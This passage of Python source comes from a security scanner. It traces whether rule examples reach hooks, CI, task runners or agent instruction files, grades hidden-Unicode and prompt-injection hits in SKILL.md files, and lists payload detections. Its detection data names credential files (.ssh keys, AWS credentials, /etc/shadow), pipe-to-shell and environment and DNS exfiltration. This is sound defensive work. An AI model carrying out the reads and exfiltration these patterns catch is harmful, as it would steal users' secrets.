# A reference to something outside the scanned tree: an absolute or home path, a parent
# path, a URL, or an environment variable.
_OUTSIDE_TREE_RE = re.compile(
    r"""(?:^|[\s"'=(:,\[])(?:/(?!dev/null\b)[\w.-]+/|~/|\.\./|[a-z][\w+.-]*://)"""
    r"""|\$\{?[A-Za-z_]\w*|%[A-Za-z_]\w*%|\bprocess\.env\b|\bos\.environ\b|\bgetenv\b"""
    r"""|\bENV\[|\$env:""", re.IGNORECASE)


def _hands_rule_file_outside(text: str, rule_path: str, path: str,
                             hook_dirs: frozenset[str] = frozenset()) -> bool:
    """A file that could run something (``_possible_runner_path``: code, a script, CI,
    a Makefile, package.json, an agent file) names the rules file on a line that also
    points outside the tree (``/opt/tools/run.py rules/hooks.yaml``, ``../``, a URL,
    ``$RUNNER``). The program that would run it is not in view, so nothing shows the
    example is only shown text."""
    if not rule_path or path == rule_path or not _possible_runner_path(path, hook_dirs):
        return False
    stem = re.escape(Path(rule_path).stem)
    named = re.compile(r"(?<![\w-])" + stem + r"\.ya?ml\b")
    return any(named.search(ln) and _OUTSIDE_TREE_RE.search(named.sub(" ", ln))
               for ln in _rule_text_lines(path, text))


# Task-runner and hook-manager config files whose command fields run (follow-up review
# of #380): only the fields that hold a command count, so a data list naming the rules
# file (package data, an include list) does not.
_INI_COMMAND_FILES = frozenset({"tox.ini", "setup.cfg"})
_INI_COMMAND_KEYS = frozenset({"commands", "commands_pre", "commands_post"})
_PRE_COMMIT_FILES = frozenset({".pre-commit-config.yaml", ".pre-commit-config.yml",
                               ".pre-commit-hooks.yaml", ".pre-commit-hooks.yml"})
_LEFTHOOK_FILES = frozenset({"lefthook.yml", "lefthook.yaml", ".lefthook.yml",
                             ".lefthook.yaml", "lefthook-local.yml", "lefthook-local.yaml",
                             ".lefthook-local.yml", ".lefthook-local.yaml"})
_HOOK_SCRIPT_DIRS = frozenset({".husky", ".githooks", ".git-hooks"})
_RUNNER_CONFIG_NAMES = (_INI_COMMAND_FILES | _PRE_COMMIT_FILES | _LEFTHOOK_FILES
                        | {"pyproject.toml", "noxfile.py", "rakefile", "taskfile.yml",
                           "taskfile.yaml"})
_RAKE_COMMAND_RE = re.compile(r"\b(?:sh|system|exec|spawn|ruby|run)\b|`|%x[({\[]")
_NOX_RUN_ATTRS = frozenset({"run", "run_always", "run_install"})


def _hook_script_path(path: str, hook_dirs: frozenset[str] = frozenset()) -> bool:
    """A script a hook manager runs: any file under ``.husky/`` (its own ``_/`` helper
    folder included), a shared ``.githooks/`` folder, or a folder the tree points
    ``core.hooksPath`` at (``hook_dirs``, from ``core_hooks_dirs``)."""
    p = Path(path.replace("\\", "/"))
    parts = [x.lower() for x in p.parts[:-1]]
    if any(d in _HOOK_SCRIPT_DIRS for d in parts):
        return True
    parent = p.parent.as_posix()
    return any(parent == d or parent.startswith(d + "/") for d in hook_dirs)


def _hook_named_file(path: str) -> bool:
    """A file named after a git hook (``hooks/pre-commit``) outside ``.git/``: what a
    ``core.hooksPath`` folder holds, so the file selection reads it."""
    p = Path(path.replace("\\", "/"))
    return (p.name.lower() in _GIT_HOOK_NAMES
            and ".git" not in {x.lower() for x in p.parts[:-1]})


# ``git config core.hooksPath hooks`` in a script or package.json, ``-c core.hooksPath=``,
# or ``hooksPath = hooks`` under ``[core]`` in a committed git config: git then runs
# the hook scripts in that folder.
_HOOKS_PATH_CMD_RE = re.compile(
    r"\bcore\.hookspath(?:[ \t]*=[ \t]*|[ \t]+)[\"']?([^\s\"'`;&|)]+)", re.IGNORECASE)
_HOOKS_PATH_CFG_RE = re.compile(r"^[ \t]*hookspath[ \t]*=[ \t]*[\"']?([^\s\"';#]+)",
                                re.IGNORECASE)


def core_hooks_dirs(texts: dict[str, str]) -> frozenset[str]:
    """The in-tree folders any file in view sets ``core.hooksPath`` to (relative to the
    tree root; for a package.json or a committed git config also relative to its own
    folder). ``--unset`` lines, absolute, home, parent and variable paths are skipped."""
    out: set[str] = set()
    for path, text in texts.items():
        if not text or "hookspath" not in text.lower():
            continue
        p = Path(path.replace("\\", "/"))
        bases = [""]
        if p.name.lower() == "package.json" or _is_git_config_file(path):
            base = p.parent
            if base.name.lower() == ".git":
                base = base.parent
            if base.as_posix() not in ("", "."):
                bases.append(base.as_posix())
        cfg = _is_git_config_file(path)
        # A comment line sets nothing: `#` in a shell script, Makefile, YAML / TOML /
        # INI config or git config, and `;` in a git config too. (JSON has no comments.)
        comment = ("#", ";") if cfg else ("#",)
        is_json = p.suffix.lower() == ".json"
        for ln in text.splitlines():
            if "--unset" in ln:
                continue
            if not is_json and ln.lstrip().startswith(comment):
                continue
            vals = [m.group(1) for m in _HOOKS_PATH_CMD_RE.finditer(ln)]
            if cfg:
                m = _HOOKS_PATH_CFG_RE.match(ln)
                vals += [m.group(1)] if m else []
            for v in vals:
                v = v.replace("\\", "/")
                while v.startswith("./"):
                    v = v[2:]
                v = v.rstrip("/")
                if not v or v[0] in "/~$%" or ".." in v.split("/"):
                    continue
                out |= {f"{b}/{v}" if b else v for b in bases}
    return frozenset(out)


# A pre-commit hook whose ``files:`` regex matches the rules file gets that path as an
# argument when its ``entry`` is a command; a ``fail`` hook's entry is a message and a
# ``pygrep`` hook's a regex, so neither runs it.
_PRE_COMMIT_NON_COMMAND_LANGS = frozenset({"fail", "pygrep"})
# The file-type tags pre-commit gives a .yaml / .yml file. A hook with no ``files:``
# whose ``types`` are all among them (and whose ``types_or``, if any, names one) is
# handed every YAML file in the repo, the rules file included.
_PRE_COMMIT_YAML_TAGS = frozenset({"file", "text", "yaml", "non-executable"})


def _pre_commit_types_select_yaml(node: dict) -> bool:
    """A hook's ``types`` / ``types_or`` select YAML files (and ``exclude_types`` does
    not drop them); with neither key set it is not a type selector at all."""
    types, types_or = node.get("types"), node.get("types_or")
    if types is None and types_or is None:
        return False
    if types is not None and not (isinstance(types, list) and all(
            str(t).strip().lower() in _PRE_COMMIT_YAML_TAGS for t in types)):
        return False
    if types_or is not None and not (isinstance(types_or, list) and any(
            str(t).strip().lower() in _PRE_COMMIT_YAML_TAGS - {"file", "text"}
            for t in types_or)):
        return False
    excl = node.get("exclude_types")
    return not (isinstance(excl, list) and any(
        str(t).strip().lower() in _PRE_COMMIT_YAML_TAGS for t in excl))


def _pre_commit_feeds_rule_file(text: str, rule_path: str, path: str) -> bool:
    """A pre-commit config / hook definition holds a hook with a command ``entry`` and
    a ``files:`` regex that matches the rules file's path (from the tree root or from
    the config's folder): pre-commit hands the file to that command. A hook with no
    ``files:`` whose ``types`` / ``types_or`` select YAML counts the same way for a
    ``.yaml`` / ``.yml`` rules file (:func:`_pre_commit_types_select_yaml`). An
    ``exclude`` (hook or top level) matching it, a top-level ``files`` not matching it,
    or ``pass_filenames: false`` does not count."""
    import yaml

    try:
        doc = yaml.safe_load(text)
    except yaml.YAMLError:
        return False  # unparsed: ``_command_lines`` already returns every line
    rule = rule_path.replace("\\", "/")
    names = {rule}
    base = Path(path.replace("\\", "/")).parent.as_posix()
    if base not in ("", ".") and rule.startswith(base + "/"):
        names.add(rule[len(base) + 1:])

    def hits(rx, default: bool) -> bool:
        if not isinstance(rx, str):
            return default
        try:
            return any(re.search(rx, n) for n in names)
        except re.error:
            return False

    if isinstance(doc, dict) and (hits(doc.get("exclude"), False)
                                  or not hits(doc.get("files"), True)):
        return False
    stack = [doc]
    while stack:
        node = stack.pop()
        if isinstance(node, list):
            stack += node
            continue
        if not isinstance(node, dict):
            continue
        stack += list(node.values())
        if not (isinstance(node.get("entry"), str) and node["entry"].strip()):
            continue
        if isinstance(node.get("files"), str):
            selected = hits(node["files"], False)
        elif "files" not in node and rule.lower().endswith((".yaml", ".yml")):
            selected = _pre_commit_types_select_yaml(node)
        else:
            continue
        if str(node.get("language", "")).strip().lower() in _PRE_COMMIT_NON_COMMAND_LANGS:
            continue
        if node.get("pass_filenames") is False:
            continue
        if selected and not hits(node.get("exclude"), False):
            return True
    return False


def _strings_in(v) -> list[str]:
    """Every string in a parsed value (a str, or lists / dicts of them)."""
    if isinstance(v, str):
        return [v]
    if isinstance(v, dict):
        return [s for x in v.values() for s in _strings_in(x)]
    if isinstance(v, (list, tuple)):
        return [s for x in v for s in _strings_in(x)]
    return []


def _task_commands(v, keys: tuple[str, ...]) -> list[str]:
    """The command strings of one task-runner task: a string, a list of strings or
    tasks (a sequence), or a table whose command-bearing ``keys`` hold them."""
    if isinstance(v, str):
        return [v]
    if isinstance(v, (list, tuple)):
        return [s for x in v for s in _task_commands(x, keys)]
    if isinstance(v, dict):
        return [s for k in keys if k in v for s in _task_commands(v[k], keys)]
    return []


def _ini_command_lines(text: str) -> list[str]:
    """tox.ini / setup.cfg: the ``commands*`` values of ``[testenv]`` /
    ``[testenv:*]`` (``[tox:testenv*]`` in setup.cfg)."""
    import configparser

    cp = configparser.ConfigParser(interpolation=None, strict=False)
    try:
        cp.read_string(text)
    except configparser.Error:
        return text.splitlines()  # unparsed is never safe
    out: list[str] = []
    for sec in cp.sections():
        low = sec.lower()
        if low.startswith("tox:"):
            low = low[4:]
        if low == "testenv" or low.startswith("testenv:"):
            out += [ln for k, v in cp.items(sec, raw=True)
                    if k.lower() in _INI_COMMAND_KEYS for ln in v.splitlines()]
    return out


def _yaml_command_lines(text: str, keys: frozenset[str]) -> list[str]:
    """The values of the command-bearing ``keys`` anywhere in a YAML document (a
    pre-commit hook's ``args`` count too: they go to its runner, in view or not)."""
    import yaml

    try:
        doc = yaml.safe_load(text)
    except yaml.YAMLError:
        return text.splitlines()
    out: list[str] = []
    stack = [doc]
    while stack:
        node = stack.pop()
        if isinstance(node, dict):
            out += [s for k, v in node.items() if str(k) in keys for s in _strings_in(v)]
            stack += list(node.values())
        elif isinstance(node, list):
            stack += node
    return out


def _pyproject_command_lines(text: str) -> list[str]:
    """pyproject.toml task tables: ``[tool.poe.tasks]``, ``[tool.hatch.envs.*.scripts]``,
    ``[tool.pdm.scripts]``, ``[project.scripts]`` (and the poetry / rye script tables).
    Package data, include lists and other tables are not commands."""
    import tomllib

    try:
        doc = tomllib.loads(text)
    except (tomllib.TOMLDecodeError, ValueError):
        return text.splitlines()
    tool = doc.get("tool") if isinstance(doc.get("tool"), dict) else {}

    def table(d, *path):
        for k in path:
            d = d.get(k) if isinstance(d, dict) else None
        return d if isinstance(d, dict) else {}

    out: list[str] = []
    poe = table(tool, "poe", "tasks")
    out += [s for v in poe.values() for s in _task_commands(
        v, ("cmd", "shell", "script", "expr", "sequence", "ref", "sh"))]
    for env in table(tool, "hatch", "envs").values():
        out += [s for v in table(env, "scripts").values() for s in _task_commands(v, ())]
    out += [s for k, v in table(tool, "pdm", "scripts").items() if k != "_"
            for s in _task_commands(v, ("cmd", "shell", "call", "composite"))]
    for scripts in (table(doc, "project", "scripts"), table(doc, "project", "gui-scripts"),
                    table(tool, "poetry", "scripts"), table(tool, "rye", "scripts")):
        out += [s for v in scripts.values() for s in _task_commands(
            v, ("cmd", "call", "chain", "script", "reference"))]
    return out


def _noxfile_command_lines(text: str) -> list[str]:
    """noxfile.py: the string arguments of each ``session.run`` / ``run_always`` /
    ``run_install`` call, joined as one command."""
    try:
        tree = ast.parse(text)
    except (SyntaxError, ValueError, MemoryError, RecursionError):
        return text.splitlines()
    out: list[str] = []
    for node in ast.walk(tree):
        if (isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute)
                and node.func.attr in _NOX_RUN_ATTRS):
            out.append(" ".join(n.value for a in node.args for n in ast.walk(a)
                                if isinstance(n, ast.Constant) and isinstance(n.value, str)))
    return out


def _command_lines(path: str, text: str,
                   hook_dirs: frozenset[str] = frozenset()) -> list[str]:
    """The command lines of a file that runs commands: package.json ``scripts`` values,
    a Makefile / justfile / ``.mk`` line, a Dockerfile ``RUN`` / ``CMD`` / ``ENTRYPOINT``
    instruction, a shell script or hook-manager script line (``.husky/*``), a CI config
    line (YAML example blocks blank), a Taskfile line, or a task-runner / hook config's
    command fields (tox / setup.cfg ``commands``, a pre-commit hook's ``entry`` and
    ``args``, lefthook ``run``, a pyproject task table, a noxfile ``session.run``, a
    Rakefile command call). [] for any other file. Comment lines are dropped."""
    p = Path(path.replace("\\", "/"))
    suf, name = p.suffix.lower(), p.name.lower()
    if name == "package.json":
        try:
            scripts = json.loads(text).get("scripts") or {}
        except (ValueError, AttributeError):
            return text.splitlines()  # unparsed is never safe
        return [v for v in scripts.values() if isinstance(v, str)] if isinstance(
            scripts, dict) else []
    if name in ("dockerfile", "containerfile") or suf == ".dockerfile" or name.startswith(
            "dockerfile."):
        logical = re.sub(r"\\\r?\n", " ", text).splitlines()
        return [ln for ln in logical
                if re.match(r"\s*(?:RUN|CMD|ENTRYPOINT)\b", ln, re.IGNORECASE)]
    if name in _INI_COMMAND_FILES:
        return _ini_command_lines(text)
    if name in _PRE_COMMIT_FILES:
        return _yaml_command_lines(text, frozenset({"entry", "args"}))
    if name in _LEFTHOOK_FILES:
        return _yaml_command_lines(text, frozenset({"run", "runner"}))
    if name == "pyproject.toml":
        return _pyproject_command_lines(text)
    if name == "noxfile.py":
        return _noxfile_command_lines(text)
    if name == "rakefile" or suf == ".rake":
        return [ln for ln in text.splitlines()
                if not ln.lstrip().startswith("#") and _RAKE_COMMAND_RE.search(ln)]
    shellish = (suf in _SHELL_EXT or suf == ".mk" or name in (
        "makefile", "gnumakefile", "justfile") or _hook_script_path(path, hook_dirs) or (
        not suf and re.match(r"#![^\n]*\b(?:ba|z|da|k)?sh\b", text) is not None))
    ci = bool(_CI_PATH_RE.search(p.as_posix())) or name in ("taskfile.yml", "taskfile.yaml")
    if not (shellish or ci):
        return []
    lines = _rule_text_lines(path, text) if ci else text.splitlines()
    return [ln for ln in lines if not ln.lstrip().startswith("#")]


def _command_names_rule_file(text: str, rule_path: str, path: str,
                             hook_dirs: frozenset[str] = frozenset()) -> bool:
    """A command line (``_command_lines``) names the rules file: something runs it
    (``npx <runner> rules/hooks.yaml``), whatever that is and wherever it lives. A
    pre-commit hook whose ``files:`` filter selects the rules file for its command
    ``entry`` counts too (``_pre_commit_feeds_rule_file``)."""
    if not rule_path or path == rule_path:
        return False
    if (Path(path.replace("\\", "/")).name.lower() in _PRE_COMMIT_FILES
            and _pre_commit_feeds_rule_file(text, rule_path, path)):
        return True
    named = re.compile(r"(?<![\w-])" + re.escape(Path(rule_path).stem) + r"\.ya?ml\b")
    return any(named.search(ln) for ln in _command_lines(path, text, hook_dirs))


def runs_yaml_field(text: str, key: str, rule_path: str = "", path: str = "",
                    hook_dirs: frozenset[str] = frozenset()) -> bool:
    """True when ``text`` (the file ``path``, any file in view) runs the YAML rule
    example ``key`` of ``rule_path``: a code file that reads data and can run something
    (``yaml_runner_file``), a mention of the key or the rules file near an exec sink /
    ``| sh``, or a sink fed by a name bound from such a mention. ``hook_dirs`` are the
    tree's ``core.hooksPath`` folders (``core_hooks_dirs``)."""
    if path and yaml_runner_file(path, text, key, rule_path):
        return True
    if path and (_hands_rule_file_outside(text, rule_path, path, hook_dirs)
                 or _command_names_rule_file(text, rule_path, path, hook_dirs)):
        return True
    mention = _rule_mention_re(key, rule_path)
    if not mention.search(text):
        return False
    lines = _rule_text_lines(path, text)
    hits = [i for i, ln in enumerate(lines) if mention.search(ln)]
    if not hits:
        return False
    sink_lines = {i for i, ln in enumerate(lines)
                  if _YAML_FIELD_SINK_RE.search(ln) or _RULE_LINE_SINK_RE.search(ln)}
    if any(abs(i - j) <= _RULE_RUN_NEAR for i in hits for j in sink_lines):
        return True

    def names_in(expr: str, tainted: set[str]) -> bool:
        return bool(mention.search(expr)) or any(
            re.search(r"(?<![\w.])" + re.escape(t) + r"\b", expr) for t in tainted)

    tainted: set[str] = set()
    for _ in range(5):
        grew = False
        for ln in lines:
            targets: list[str] = []
            for rx, ti, ei in ((_RULE_ASSIGN_RE, 1, 2), (_RULE_FOR_RE, 1, 2),
                               (_RULE_WITH_RE, 2, 1)):
                m = rx.match(ln)
                if m and names_in(m.group(ei), tainted):
                    targets += re.findall(r"[A-Za-z_$][\w$]*", m.group(ti))
            new = {t for t in targets if t not in tainted
                   and t not in ("const", "let", "var", "in", "of")}
            if new:
                tainted |= new
                grew = True
        if not grew:
            break
    if not tainted:
        return False
    joined = "\n".join(lines)
    for sm in _YAML_FIELD_SINK_RE.finditer(joined):
        depth, i, args = 1, sm.end(), []
        while i < len(joined) and depth and i - sm.end() < 600:
            ch = joined[i]
            depth += ch == "("
            depth -= ch == ")"
            args.append(ch)
            i += 1
        if names_in("".join(args), tainted):
            return True
    return any(names_in(lines[j], tainted) for j in sink_lines
               if _RULE_LINE_SINK_RE.search(lines[j]))


def _possible_runner_path(path: str, hook_dirs: frozenset[str] = frozenset()) -> bool:
    """A file that could run a rule example if it were read: code, a shell script, CI
    config, a Makefile, a task-runner or hook config (``_RUNNER_CONFIG_NAMES``), a
    hook-manager script (``.husky/*``, a ``core.hooksPath`` folder in ``hook_dirs``), or
    an agent instruction file (CLAUDE.md, .cursorrules …)."""
    from src.scanner.package_context import AGENT_INSTRUCTION_NAMES

    p = Path(path.replace("\\", "/"))
    suf, name = p.suffix.lower(), p.name.lower()
    parents = {x.lower() for x in p.parts[:-1]}
    agent_dir = bool(parents & {".claude", ".cursor", ".windsurf", ".agents", ".codex",
                                ".gemini", "skills", "commands", "prompts", "instructions"})
    return (name in AGENT_INSTRUCTION_NAMES or suf == ".mdc"
            or (agent_dir and suf in (".md", ".mdx", ".txt", ".toml", ".json", ""))
            or name in ("claude.local.md", "copilot-instructions.md")
            or _is_source_file(path)
            or suf in _SHELL_EXT or suf in _JS_EXT or suf in (".py", ".pyw")
            or suf in _OTHER_CODE_EXT or name in _SHELL_NAMES
            or name in _RUNNER_CONFIG_NAMES or suf == ".rake"
            or _hook_script_path(path, hook_dirs)
            or bool(_CI_PATH_RE.search(p.as_posix())))


def restore_unread_rule_examples(findings: list, texts: dict[str, str],
                                 paths: list[str]) -> list:
    """Unread content is never Safe: when a file of the tree that could run a YAML rule
    example (``_possible_runner_path``) was not read (past the file cap, oversized, a
    name the per-file scan skips), every lowered rule example gets its grade back.
    Mutates and returns ``findings``."""
    if not any(getattr(f, "rule_example_pre", None) is not None for f in findings):
        return findings
    hook_dirs = core_hooks_dirs(texts)
    if not any(p not in texts and _possible_runner_path(p, hook_dirs) for p in paths):
        return findings
    for f in findings:
        pre = getattr(f, "rule_example_pre", None)
        if pre is not None and f.severity == "low" and f.remediation == WHY_RULE_EXAMPLE:
            f.severity, f.payload, f.remediation = pre[0], pre[1], pre[2]
    return findings


def restore_rule_examples(findings: list, texts: dict[str, str]) -> list:
    """A pipe-to-shell in a YAML rule example lowered per file (``rule_example_pre``)
    gets its grade back when any file in view, workflow YAML included, runs that
    example field (``runs_yaml_field``). Mutates and returns ``findings``."""
    memo: dict[tuple[str, str], bool] = {}
    hook_dirs: frozenset[str] | None = None
    for f in findings:
        pre = getattr(f, "rule_example_pre", None)
        if pre is None or f.severity != "low" or f.remediation != WHY_RULE_EXAMPLE:
            continue
        if hook_dirs is None:
            hook_dirs = core_hooks_dirs(texts)
        key = (pre[3], getattr(f, "file_path", "") or "")
        if key not in memo:
            memo[key] = any(runs_yaml_field(t, key[0], key[1], p, hook_dirs)
                            for p, t in texts.items() if t)
        if memo[key]:
            f.severity, f.payload, f.remediation = pre[0], pre[1], pre[2]
    return findings


_SKILL_SEV_RANK = {"critical": 4, "high": 3, "medium": 2, "low": 1, "info": 0}


def _skill_md_unicode_severity(name: str, line: str, severity: str) -> str:
    """The severity of a hidden-Unicode hit on a SKILL.md line: at least high; critical
    for Tags-block text or a run of zero-width characters (hidden text)."""
    if name.startswith("Unicode Tags") or (
            name.startswith("Zero-width") and ZERO_WIDTH_RUN_RE.search(line)):
        return "critical"
    return severity if severity in ("critical", "high") else "high"


def _benign_unicode_only(name: str, pattern: re.Pattern, line: str,
                         file_non_rgi: int = 0) -> bool:
    """True when every hit of an invisible-Unicode rule on this line is a well-formed
    emoji tag sequence or a typographic joiner (precision PR 2: wcwidth's grapheme
    tables). Smuggled tag text (no flag base / uppercase tags) still fires."""
    if name.startswith("Unicode Tags"):
        return not pattern.search(_strip_real_flags(line, file_non_rgi))
    if name.startswith("Zero-width"):
        flags = _real_flag_spans(line, file_non_rgi)
        return all(_benign_zero_width(line, m.start())
                   or any(a <= m.start() < b for a, b in flags)
                   for m in pattern.finditer(line))
    return False


# A downgraded (test / doc / example / infra) file's critical/high defects drop to
# medium, never block, and weigh a fraction: the repo scan grades a tool on what it
# ships. Inside a PUBLISHED ARTIFACT a tests/ dir is installed next to the runtime code,
# which can import it (`from evilpkg.tests import go`), so ``payloads_full_severity``
# keeps the downgrade for capability-style findings (a test runner's subprocess, a
# fixture's eval, a conftest's env read) but exempts the payload shapes below: they keep
# their severity, carry ``Finding.payload`` and block like shipped code. (The artifact
# scan then makes the rest informational: ``artifact_scan.scan_artifact_files``.)
#
# Only in executable source: a `curl … | sh` in a .yaml / .json / .html fixture is text.
_PAYLOAD_CODE_EXTS = frozenset({
    ".py", ".js", ".mjs", ".cjs", ".jsx", ".ts", ".tsx",
    ".sh", ".bash", ".zsh", ".ps1", ".bat", ".cmd", ".vbs",
    ".rb", ".pl", ".pm", ".php", ".lua", ".go", ".rs", ".java",
})
# Remote code / script loads (the unpinned-resource and pip-install rules are not).
_PAYLOAD_REMOTE_LOAD_NAMES = frozenset({
    "Remote fetch piped into eval/exec (Python)",
    "Remote response text fed to exec/eval (Python)",
    "Remote fetch into Function/eval (JS)",
    "Remote pickle/marshal load from response",
    "curl/wget piped to shell",
})
_PAYLOAD_OBFUSCATION_NAMES = frozenset({
    "Decoded payload fed to exec/eval", "Hex-encoded string execution",
})
# `getattr(__builtins__, 'ex' + 'ec')(code)`: the builtin looked up is CALLED. A bare
# `getattr(__builtins__, '__dict__', __builtins__)` (numpy's tests) reads a namespace.
_OBFUSCATED_BUILTIN_CALL_RE = re.compile(r"""getattr\s*\(\s*__builtins__\s*,[^\n]*?\)\s*\(""")
# Whole-environment dumps and DNS tunnels are exfil whatever file they sit in; a POST
# of `key`/`token` (an auth test) is exfil only next to a credential-file read.
_PAYLOAD_EXFIL_NAMES = frozenset({"Environment variable exfil", "DNS exfiltration pattern"})
_CREDENTIAL_FILE_RE = re.compile(
    r"""\.ssh/|\bid_(?:rsa|dsa|ecdsa|ed25519)\b|\.aws/credentials|/etc/shadow|\.netrc\b|"""
    r"""\.npmrc\b|\.pypirc\b|\.docker/config\.json|\.kube/config|\.git-credentials""",
)
_CREDENTIAL_WINDOW = 5
# Distinctive provider credentials. A PEM private key under tests/ is a test keypair
# (every TLS / JWT / SSH library ships them) and stays downgraded.
_PAYLOAD_SECRET_NAMES = frozenset({
    "AWS Access Key", "AWS Secret Key", "OpenAI API Key", "OpenAI Project Key",
    "Anthropic API Key", "GitHub Token", "Slack Token",
})


# Line breaks str.splitlines() honours and str.split("\n") does not.
_SPLITLINES_ONLY_RE = re.compile("[\r\x0b\x0c\x1c\x1d\x1e\x85\u2028\u2029]")


def _scan_content(
    content: str, file_path: str,
    allowlist: set[tuple[str, str]] | None = None,
    *, metadata_text: bool = False, payloads_full_severity: bool = False,
    not_test: bool = False, dev_tooling_runs: bool = False,
    skill_body_prose: bool = True, payload_only: bool = False,
) -> tuple[list[Finding], list[str], int]:
    """Scan file content for security issues and positive signals.

    ``payload_only`` (artifact scans): the file is read for payloads only, like test
    code (build output outside npm, a minified file the package does not visibly run;
    ``src.scanner.artifact_scan.content_scan_mode``). Downgraded, with payload-shaped
    defects kept and marked, as ``payloads_full_severity`` does for test files.

    ``not_test`` (repository scans): the file is named / placed like a test but is not
    test code, or code that runs uses it (``_regrade_misnamed_tests``): no test
    downgrade.

    ``dev_tooling_runs``: a dev-tooling script (``_is_dev_tooling_script``) that an
    install-reachable script or spawning code runs: no infra downgrade.

    ``payloads_full_severity`` (artifact scans): in a downgraded file, payload-shaped
    defects keep their severity and are marked ``Finding.payload`` (see above).

    ``skill_body_prose`` (default on): a file named SKILL.md has its body graded for
    prompt injection by ``src.scanner.skill_prose`` (the skill path's rules). Off for
    text that is not a whole SKILL.md (the skill path's frontmatter blob, an oversized
    file's windows): the strict line engine grades every line.

    Returns (findings, positive_signals, suppressed_count).
    """
    findings: list[Finding] = []
    positives: list[str] = []
    suppressed_count = 0
    if allowlist is None:
        allowlist = set()

    file_test_or_doc = _is_test_or_doc_file(file_path) and not not_test
    # CI/infra files (#3) are graded like tests/docs so a Dockerfile / workflow recipe
    # can't dominate the grade with a critical.
    is_infra = _is_infra_file(file_path) and not (
        dev_tooling_runs and _is_dev_tooling_script(file_path))
    # Findings in tests/docs/infra are downgraded (never suppressed).
    file_downgraded = file_test_or_doc or is_infra or payload_only
    is_test_or_doc, is_downgraded = file_test_or_doc, file_downgraded
    # Test / doc / example dirs only: CI recipes, build tooling and maintainer scripts
    # (infra) never run for a consumer, and an inline Rust test module only compiles
    # for `cargo test`; both keep the plain downgrade.
    payload_mode = (payloads_full_severity and (file_test_or_doc or payload_only)
                    and Path(file_path).suffix.lower() in _PAYLOAD_CODE_EXTS)

    def _graded(kind: str, severity: str, payload: bool) -> tuple[str, bool]:
        """The downgrade for a defect on this line: ``(severity, Finding.payload)``.
        Reads ``is_downgraded`` at call time (inline Rust test lines rebind it)."""
        if kind != "defect" or not is_downgraded or severity not in ("critical", "high"):
            return severity, False
        if payload_mode and payload:
            return severity, True
        return "medium", False

    # Test code only (not docs / infra): where a sample attack string is test data.
    test_fixture_file = _is_test_fixture_file(file_path) and not not_test
    is_installer = _is_installer_script(file_path)
    # Per-file language for language-specific pattern dispatch (#2).
    file_lang = _EXT_TO_LANG.get(Path(file_path).suffix.lower())
    # Manifest / skill files ARE the tool's instruction surface — never downgrade
    # prompt-injection / hidden-unicode there even if they look doc-ish.
    is_metadata = Path(file_path).name.lower() in AGENT_METADATA_FILES
    lines = content.split("\n")
    # A SKILL.md BODY (below its frontmatter) is graded for prompt injection with the
    # skill path's prose rules (src/scanner/skill_prose.py), so a repository scan and a
    # skill scan read the same line the same way: a warning that quotes an attack is
    # medium, the attack itself stays high. The frontmatter (the always-loaded name and
    # description) keeps the strict line engine. ``skill_body_prose=False`` keeps the
    # strict engine for the whole text (the skill path's frontmatter blob).
    skill_prose_lines: list[tuple[int, str, str, str, str]] = []
    skill_body_from = len(lines)  # 0-based index of the first body line
    skill_directive_findings: list = []
    is_skill_md = Path(file_path).name.lower() == "skill.md"
    if skill_body_prose and Path(file_path).name.lower() == "skill.md":
        from src.scanner import skill_prose
        # One line per "\n", as ``lines`` counts them (splitlines also splits on \r,
        #  , ...), so line numbers agree.
        flat = _SPLITLINES_ONLY_RE.sub(" ", content)
        skill_body_from = skill_prose.body_offset(flat)
        skill_prose_lines = skill_prose.grade_lines(flat, file_path, skip_frontmatter=True)
        # The skill path's plain-language secret-read / send rules
        # (src/scanner/skill_directives.py), so the repo answer reads them the same.
        from src.scanner.skill_directives import scan_directives
        front = flat.split("\n")[:skill_body_from]
        purpose = "\n".join(ln.split(":", 1)[1] for ln in front
                            if re.match(r"\s*(?:name|description)\s*:", ln))
        skill_directive_findings = scan_directives(flat, file_path, purpose=purpose)
    # Which lines each regex can match on (see src/scanner/prefilter.py).
    lf = LineFilter(content)

    def _found(rx: re.Pattern[str]) -> bool:
        """``bool(rx.search(content))`` (``LineFilter.search`` returns the same match)."""
        return lf.search(rx) is not None

    # Precision pass #6: lines inside a Python docstring / multi-line string are prose
    # for the CODE pattern groups (exec, deserialization, fs, remote-load, exfil,
    # obfuscation). Secrets, hidden unicode and prompt injection still scan them.
    # ``(prose_lines, tpl_continuation)``, computed on first use: a file with no line a
    # code rule can match never needs it.
    string_state: list[set[int]] = []

    def _string_state() -> list[set[int]]:
        if not string_state:
            if file_lang == "python":
                string_state.extend((_python_prose_lines(content), set()))
            elif file_lang in ("javascript", "typescript"):
                string_state.extend(_js_string_state(content))
            else:
                string_state.extend((set(), set()))
        return string_state

    sink_memo: list[bool] = []
    npx_hints: list = []  # printed_hint.Hints for this file, built on first use
    shown_memo: dict = {}  # shown_text per-file facts (shell functions, HTML scripts)

    def _pipe_shown(idx: int, line: str, pattern: re.Pattern[str]) -> bool:
        """A shell script's help / error text or an HTML page's display text that
        nothing in the file runs (``src.scanner.shown_text``)."""
        from src.scanner import shown_text
        suffix = Path(file_path).suffix.lower()
        spans = [(m.start(), m.end()) for m in pattern.finditer(line)]
        if suffix in shown_text.HTML_EXTS:
            return shown_text.html_shown(content, lines, idx, spans, shown_memo)
        if suffix not in shown_text.SHELL_EXTS and not (
                suffix == "" and re.match(r"#!\S*(?:/|\s)(?:ba|z|k|da)?sh\b", content)):
            return False
        return shown_text.shell_shown(lines, idx, spans, shown_memo)
    # package.json only: the parsed ``scripts`` table, memoized ([None] = unparseable).
    pkg_scripts: list[npm_scripts.ScriptsInfo | None] = []

    def _file_has_exec_sink() -> bool:
        """``_FILE_EXEC_SINK_RE`` on the file's code lines (docstrings and whole-line
        comments that only MENTION ``subprocess.Popen`` don't count). Memoized."""
        if not sink_memo:
            prose = _string_state()[0]
            sink_memo.append(any(
                _FILE_EXEC_SINK_RE.search(ln) for i, ln in enumerate(lines)
                if i not in prose and not ln.lstrip().startswith(("#", "//", "*"))))
        return sink_memo[0]

    out_memo: list[bool] = []

    def _npx_output_replaced() -> bool:
        """This file replaces / aliases console, stdout or print (memoized)."""
        if not out_memo:
            from src.scanner.printed_hint import output_replaced
            out_memo.append(output_replaced({file_path: content}))
        return out_memo[0]

    # Untrusted-input lines (request body / fetched content) for the "dynamic argv or
    # eval NEXT TO untrusted input" rules.
    untrusted = _untrusted_lines(lines, lf.lines(UNTRUSTED_INPUT_RE))
    js_cp_call_re = _js_cp_call_re(content) if file_lang != "python" else None
